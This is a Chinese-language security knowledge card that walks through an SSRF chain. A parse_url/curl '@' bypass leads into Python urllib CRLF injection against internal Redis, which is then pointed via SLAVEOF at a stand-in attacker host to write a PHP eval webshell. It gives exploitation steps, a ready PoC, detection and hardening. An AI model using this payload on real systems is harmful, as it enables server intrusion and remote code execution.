---
id: web-generic-ssrf-urllib-crlf-redis-slaveof-shell
title: 仅 HTTP 的 SSRF 借 Python urllib CRLF 注入打内网 Redis：请求行注入内联命令 AUTH/CONFIG SET/SLAVEOF 写 shell
type: scenario
domain: web
path: web/generic/ssrf
technique: http-only-ssrf-urllib-crlf-redis-slaveof
tags:
- ssrf
- crlf
- urllib
- redis
- slaveof
- master-slave
- parse-url
- userinfo
- webshell
- multi-hop
cve:
- CVE-2019-9740
- CVE-2019-9947
severity: critical
confidence: medium
affected_versions: Python urllib（原文：该漏洞存在于 2.7.10 之前、3.4.4 之前；2019 年 CVE-2019-9740 原文标注对应 3.7.x、2.7.16，并提及 CVE-2019-9947）
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V963
  verified_at: '2026-11-18T08:16:10+08:00'
  notes: 已对照原文全文并补读图42/43/45/47/51/52（47 为接收端的 Burp 请求、52 的 FULLRESYNC RDB 含 <?php eval($_REQUEST['okok']);?>）核对：parse_url/curl 多@外层绕过、内层 Python-urllib/3.7 CRLF 请求行注入、Redis 内联 AUTH/CONFIG SET/SLAVEOF 写 shell 全链与原文一致；确认最终落地 shell.php。修正 affected_versions 与触发条件：原文『CVE-2019-9740 对应版本 3.7.x 以及 2.7.16 以及 CVE-2019-9947』并未把 2.7.16 归给 9947，已改为忠实引述（<2.7.10、<3.4.4；9740 对应 3.7.x、2.7.16，另提及 9947）。多链合并合理：dict/HTTP-gopher-RESP/gopher-MySQL/FastCGI/主从 rogue/urllib CRLF 原语/parse_url 差异均已存在独立卡（已逐一 show 确认），本卡只保留『HTTP-only SSRF + urllib CRLF + Redis SLAVEOF 写 shell』这条组合链。链完整到 webshell；未在本机复现。
url: /docs/web/generic/ssrf/web-generic-ssrf-urllib-crlf-redis-slaveof-shell/
draft: false
kb_aliases:
- HTTP-only SSRF 打 Redis
- urllib CRLF 打 Redis
- 双层 SSRF 链
- parse_url curl userinfo 绕过
- CVE-2019-9740 Redis
- SLAVEOF 写 shell
- doyouknowssrf 解法
---

# 一句话结论

当外层 SSRF 只允许 http/https（无法用 gopher/dict）、而内网还有一台用 Python urllib 抓取用户 URL 的服务时，可利用受影响 urllib 的 CRLF 注入（CVE-2019-9740/CVE-2019-9947）在内层 HTTP 请求行中插入 `\r\n`，让目标 Redis 按内联协议逐行执行 `AUTH`、`CONFIG SET dir`、`CONFIG SET dbfilename`、`SLAVEOF <攻击机> <端口>`，再由恶意主库同步一份含 PHP 代码的伪 RDB 文件落地 webshell；外层的 PHP `parse_url`/curl 多 `@` 解析差异可绕过「仅公网 IP + 80/443 端口」的校验，把请求送进内网服务。

# 原理

- **外层过滤绕过（parse_url vs libcurl）**：校验代码先 `parse_url($url)`，端口不在 80/443 直接拒绝、host 为 IP 字面量时用 `filter_var` 拒绝私网。构造 `http://foo@127.0.0.1:6379 @www.example.com/`：`parse_url` 按最后一个 `@` 划分 userinfo/host，得到 host=`www.example.com`、`127.0.0.1:6379 ` 全部落在 userinfo（端口字段为空），非 IP 的 host 在 `$safe=false` 时又不做 DNS 解析，校验放行；而 libcurl 按第一个 `@` 解析，实际连接 `127.0.0.1:6379`（或本例中先连接内网 5000 端口的 urllib 服务）。同族解析差异详见关联卡。
- **内层 CRLF 注入**：受影响版本的 Python urllib 把用户 URL 直接拼进请求行，不拒绝 URL 中的 CR/LF。把内层 URL 写成 `http://127.0.0.1:6379/ HTTP/1.1\r\nauth 123456\r\nconfig set dir /var/www/html\r\n...`，urllib 发出的报文变成多行：第一行 `GET / HTTP/1.1`，后续每一行都被 Redis 的内联协议（按行读、空白分词）当成一条命令执行；urllib 追加的 `HTTP/1.1`/Host 等行只会得到 `ERR unknown command`，不影响前面命令生效。
- **协议混淆为什么成立**：外层限制「协议必须是 http」只约束 SSRF 客户端使用的 scheme；内层 HTTP 客户端在序列化请求行时被 CRLF 打断，实际向 Redis 发送的是行式文本，等价于用 HTTP 客户端「说」Redis 内联协议——不需要 gopher/dict。
- **写 shell 的命令序列**：`AUTH <弱口令>`（原文环境爆破得到）→ `CONFIG SET dir /var/www/html` → `CONFIG SET dbfilename shell.php` → `SLAVEOF <攻击机IP> <恶意主库端口>`。目标 Redis 作为从库向攻击者主库 PSYNC，主库返回 FULLRESYNC 与一份「RDB」数据（实际内容为 `<?php eval($_REQUEST['okok']); ?>` 等 PHP 代码），从库将其保存到 dir/dbfilename 指定的 `/var/www/html/shell.php`，访问即执行；也可改走 `MODULE LOAD` 恶意模块获得命令执行（见关联卡）。
- **前提与边界**：内层 Python 版本必须落在受影响区间；Redis 允许 CONFIG/SLAVEOF；攻击机主库能被目标回连；外层只有 http 可用时该链才明显优于 gopher 方案。

# 触发条件

- 外层存在 SSRF，且只允许 `http/https`（gopher/dict 被封），校验使用 `parse_url` + `filter_var` + 端口白名单这类「先校验后把原始 URL 交给 curl」的模式。
- 内网存在使用受影响 Python urllib（原文标注 <2.7.10、<3.4.4；2019 年 CVE-2019-9740 对应 3.7.x、2.7.16，并提及 CVE-2019-9947）抓取用户 URL 的 HTTP 服务（如 URL 预览/抓取接口，原文为内网 5000 端口服务，响应头 `Python-urllib/3.7`）。
- 内网 Redis 可从该服务访问，未授权或弱口令（原文爆破出 `123456`），`CONFIG SET`/`SLAVEOF` 未被禁用/改名。
- 攻击机可被目标 Redis 回连（用于主从复制同步伪 RDB）。

# 利用步骤

1. **探内网**：用外层 SSRF 访问 `http://127.0.0.1:<port>/` 等地址，从响应头/提示判断内网服务与 Python-urllib 版本，定位接受 `url=` 参数的内层抓取服务。
2. **绕过外层校验**：提交 `url=http://foo@127.0.0.1:<内层端口>%20@<公网域名>/` 形式的地址，让 parse_url 看到公网 host、curl 连接内网（必要时调整 `%20`/空格与端口位置以适配目标校验）。
3. **验证 CRLF**：在内层 `url` 参数中放入 `%0D%0A` 与一条无害 Redis 命令（如 `info`/`ping`），观察 Redis 回显或行为，确认内联命令被执行。
4. **构造命令序列**：依次放入 `auth <弱口令>`、`config set dir <web 根>`、`config set dbfilename shell.php`、`slaveof <攻击机> <主库端口>`，末尾用一个 `foo: ` 之类的伪行吸收 urllib 追加的尾部。
5. **起恶意主库**：在攻击机启动 redis-rogue-server 等工具，返回包含 PHP 代码的伪 RDB（或模块），等待目标 PSYNC/FULLRESYNC。
6. **验证 getshell**：访问 `/shell.php` 或蚁剑连接；清理从库配置（`slaveof no one`）并删除落地文件。

# PoC

```text
# 外层绕过 + 内层 CRLF 注入（URL 编码前形态；实际提交时 %0D%0A、%20 需编码）
url=http://foo@127.0.0.1:5000 @www.example.com/?url=http://127.0.0.1:6379/ HTTP/1.1%0D%0Aauth%20123456%0D%0Aconfig%20set%20dir%20/var/www/html%0D%0Aconfig%20set%20dbfilename%20shell.php%0D%0Aslaveof%20<ATTACKER_IP>%20<MASTER_PORT>%0D%0Afoo%3A%20
```

内层 urllib 实际向 Redis 发出的行式报文（概念）：

```http
GET / HTTP/1.1
auth 123456
config set dir /var/www/html
config set dbfilename shell.php
slaveof <ATTACKER_IP> <MASTER_PORT>
foo:  HTTP/1.1
Host: 127.0.0.1:6379
```

恶意主库侧同步的 payload 示例（原文截图）：

```php
<?php eval($_REQUEST['okok']); ?>
```

原文最终落地 `/var/www/html/shell.php` 并用蚁剑连接成功。

# 变体与关联

- CRLF 原语与版本细节：[[web-generic-crlf-python-urllib-status-line-request-splitting-ssrf]]（CVE-2016-5699/CVE-2019-9740/CVE-2019-9947 的请求行/请求拆分通用手法）；本卡是其在「HTTP-only SSRF 说 Redis 内联协议」场景的具体链。
- 外层过滤绕过：[[web-generic-ssrf-php-parse-url-libcurl-multi-at-differential]]（多 `@` 解析差异）、[[web-generic-ssrf-url-userinfo-prefix-allowlist-bypass]]（userinfo 前缀白名单混淆）。
- Redis 主从写 shell / RCE：[[pentest-initial-access-redis-master-slave-rogue-server-rce]]（redis-rogue-server 加载恶意模块）、[[pentest-initial-access-redis-resp-bulk-payload-gopher-encoding]]（gopher RESP 编码与多层 URL 编码）。
- gopher/dict 可用时的直连方案：[[web-generic-ssrf-redis-lfi-requirepass-gopher-auth-write-shell]]、[[pentest-initial-access-redis-dict-single-command-writefile-chain]]。
- 变体：CRLF 注入点可换成 URL 的 path/query/端口后位置；Redis 命令可改为 `MODULE LOAD` 恶意 .so；弱口令可换未授权或从配置泄露；内层服务可换成任意使用受影响 urllib 的抓取接口。
- 边界：Python 已修复、内层服务改用 requests/httpx、Redis 禁用 CONFIG/SLAVEOF 或强口令、攻击机不可被回连、外层严格重建 URL 时链不成立。

# 检测与防御

- 检测：发往外层 SSRF 的参数中出现 `%0d%0a`/`%0D%0A`、`auth `、`config set`、`slaveof`/`replicaof` 等 Redis 命令关键字与 URL 混合；内网 HTTP 服务日志里出现请求行后跟非 HTTP 行；Redis 侧出现异常的 `SLAVEOF`/`FULLRESYNC` 与 CONFIG 修改。
- 修复：升级 Python 至修复版本；SSRF 端不要信任原始 URL，解析校验后重新序列化，禁止 userinfo 与多 `@`，仅允许白名单主机与端口；内层抓取服务对外部 URL 做严格校验。
- 加固：Redis 设置强口令、`rename-command` 禁用 CONFIG/SLAVEOF/MODULE、限制来源 IP 与 protected-mode；Web 根目录不可被 Redis 进程写入；出站流量白名单；监控 Web 目录新增 PHP 文件与 Redis 复制日志。
